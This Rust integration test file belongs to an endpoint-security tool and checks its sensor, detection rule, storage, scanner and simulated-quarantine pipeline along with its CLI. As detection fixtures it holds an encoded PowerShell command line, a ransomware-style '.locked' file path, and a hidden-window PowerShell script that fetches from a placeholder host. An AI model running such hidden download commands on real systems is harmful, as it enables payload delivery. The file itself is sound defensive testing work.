use sentinel_containment::{ContainmentEngine, EnforcementMode};
use sentinel_core::sensor::{
    collect_and_dispatch, MockEtwProvider, MockKernelSensor, RawSensorKind, RawSensorPacket,
};
use sentinel_events::{EventBus, EventQueue, EventType, SecurityEvent};
use sentinel_ipc::Verdict;
use sentinel_policy::{PolicyConfig, PolicyLevel, PolicyManager};
use sentinel_rules::{RuleLoader, RuleRegistry, ThreatSeverity};
use sentinel_scanner::{collect_targets, scan_parallel, FileKind};
use sentinel_storage::{QuarantineRecord, SqliteRepository, StorageRepository};
use std::fs;
use std::path::PathBuf;
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};

fn temp_test_dir(tag: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir = std::env::temp_dir().join(format!(
        "syborf_sentinel_{tag}_{}_{nanos}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

#[test]
fn end_to_end_sensor_rules_storage_policy_containment_pipeline() {
    let work = temp_test_dir("e2e");
    let db_path = work.join("e2e_sentinel.db");
    let repo = SqliteRepository::open(db_path).expect("open repository");

    // 1. Policy validation and application
    let policy_file = work.join("policy.json");
    fs::write(
        &policy_file,
        "{\n  \"powershell\": \"strict\",\n  \"scripts\": \"restricted\",\n  \"network\": \"monitor\"\n}\n",
    )
    .expect("write policy file");

    let mut policy_mgr = PolicyManager::new();
    let cfg = policy_mgr.load_policy(&policy_file).expect("load policy");
    let summary = policy_mgr.apply_policy(cfg.clone()).expect("apply policy");
    assert!(summary.encoded_powershell_blocked);
    assert!(summary.script_containment_active);
    assert!(!summary.network_blocking_active);
    assert_eq!(cfg.powershell, PolicyLevel::Strict);

    repo.save_policy("e2e", &cfg.to_json(), 1700000001)
        .expect("save policy");
    let loaded_json = repo
        .load_latest_policy()
        .expect("query latest policy")
        .expect("policy present");
    let parsed_back = PolicyConfig::from_json(&loaded_json).expect("reparse saved policy");
    assert_eq!(parsed_back, cfg);

    // 2. Sensor packet -> ETW + EventBus -> EventQueue -> RuleRegistry -> SqliteRepository
    let mut sensor = MockKernelSensor::with_packets(vec![
        RawSensorPacket {
            protocol_version: 1,
            kind: RawSensorKind::ProcessCreate,
            process_id: 9001,
            parent_process_id: 400,
            timestamp: 1700000010,
            image_or_path: r"C:\Windows\System32\powershell.exe".into(),
            command_line: "powershell.exe -EncodedCommand ZQBjAGgAbwA=".into(),
        },
        RawSensorPacket {
            protocol_version: 1,
            kind: RawSensorKind::FileCreate,
            process_id: 9002,
            parent_process_id: 9001,
            timestamp: 1700000011,
            image_or_path: r"C:\Users\Victim\important_docs.locked".into(),
            command_line: String::new(),
        },
    ]);
    let etw = MockEtwProvider {
        enabled: true,
        ..Default::default()
    };
    let bus = EventBus::new();
    let rx = bus.subscribe();
    let dispatched = collect_and_dispatch(&mut sensor, &bus, &etw).expect("dispatch packets");
    assert_eq!(dispatched, 2);

    let queue = EventQueue::new(16);
    for _ in 0..dispatched {
        let ev = rx.recv().expect("receive event");
        assert!(!queue.push(ev), "enqueue event without eviction");
    }

    let registry = RuleLoader::load_default_rules();
    assert!(registry.len() >= 5);

    let mut total_detections = 0usize;
    while let Some(ev) = queue.try_pop() {
        repo.save_event(&ev).expect("save event");
        let hits = registry.evaluate_event(&ev);
        let (max_sev, score) = RuleRegistry::summarize(&hits);
        assert!(max_sev >= ThreatSeverity::High);
        assert!(score >= 70);
        for hit in &hits {
            repo.save_detection(&ev, hit).expect("save detection");
            total_detections += 1;
        }
    }
    assert!(total_detections >= 2);

    assert_eq!(repo.query_events(10).expect("query events").len(), 2);
    assert!(repo.query_detections(10).expect("query detections").len() >= 2);

    // 3. Scanner + Simulation Containment + Quarantine persistence
    let sample_ps1 = work.join("suspicious.ps1");
    fs::write(
        &sample_ps1,
        "powershell -w hidden -Command \"Invoke-WebRequest http://example.invalid/p\"",
    )
    .expect("write sample ps1");
    let benign_bat = work.join("benign.bat");
    fs::write(&benign_bat, "@echo off\r\necho hello sentinel\r\n").expect("write benign bat");

    let targets = collect_targets(&work, true).expect("collect targets");
    let scan_reports = scan_parallel(&targets, 2);
    let ps1_report = scan_reports
        .iter()
        .filter_map(|r| r.as_ref().ok())
        .find(|r| r.kind == FileKind::Ps1)
        .expect("ps1 scan report");
    assert_ne!(ps1_report.verdict, Verdict::Clean);

    let mut containment = ContainmentEngine::new(EnforcementMode::Simulation);
    let vault_dir = work.join("vault");
    let action = containment
        .quarantine_file(&sample_ps1, &vault_dir, &ps1_report.sha256_hex, "e2e-test")
        .expect("simulate quarantine");
    assert!(!action.executed, "default mode must be Simulation");
    assert!(sample_ps1.exists(), "Simulation must not move file");

    let block_action = containment.block_hash(&ps1_report.sha256_hex, "e2e-block");
    assert!(block_action.executed);
    assert!(containment.is_hash_blocked(&ps1_report.sha256_hex));

    repo.save_quarantine_record(&QuarantineRecord {
        id: 0,
        timestamp: action.timestamp,
        original_path: sample_ps1.display().to_string(),
        vault_path: vault_dir.display().to_string(),
        sha256_hex: ps1_report.sha256_hex.clone(),
        mode: "Simulation".into(),
        reason: "e2e-test".into(),
    })
    .expect("save quarantine record");
    assert_eq!(
        repo.query_quarantine(10).expect("query quarantine").len(),
        1
    );

    // Ensure event serialization round-trips inside integration boundary
    let direct = SecurityEvent::now(EventType::NetworkConnect, 123, "curl.exe", "192.0.2.1:443");
    let parsed = SecurityEvent::from_json(&direct.to_json()).expect("event json roundtrip");
    assert_eq!(parsed.event_type, EventType::NetworkConnect);

    let _ = fs::remove_dir_all(&work);
}

#[test]
fn cli_subcommands_execute_successfully() {
    let bin = env!("CARGO_BIN_EXE_sentinel-cli");
    let work = temp_test_dir("cli_live");
    for sub in ["status", "health", "update", "policy"] {
        let out = Command::new(bin)
            .arg(sub)
            .output()
            .expect("spawn sentinel-cli");
        assert!(
            out.status.success(),
            "subcommand `{sub}` failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }

    let monitor_out = Command::new(bin)
        .args([
            "monitor",
            "--watch",
            &work.display().to_string(),
            "--cycles",
            "2",
            "--interval-ms",
            "100",
        ])
        .output()
        .expect("spawn sentinel-cli monitor");
    assert!(
        monitor_out.status.success(),
        "monitor failed: {}",
        String::from_utf8_lossy(&monitor_out.stderr)
    );

    let bundle = work.join("bundle.txt");
    fs::write(&bundle, b"Syborf Sentinel verified payload").expect("write bundle");
    let report = sentinel_scanner::scan_single_file(&bundle).expect("hash bundle");
    let verify_out = Command::new(bin)
        .args([
            "update",
            "--verify",
            &bundle.display().to_string(),
            &report.sha256_hex,
        ])
        .output()
        .expect("spawn update --verify");
    assert!(
        verify_out.status.success(),
        "update --verify failed: {}",
        String::from_utf8_lossy(&verify_out.stderr)
    );

    let _ = fs::remove_dir_all(&work);
}
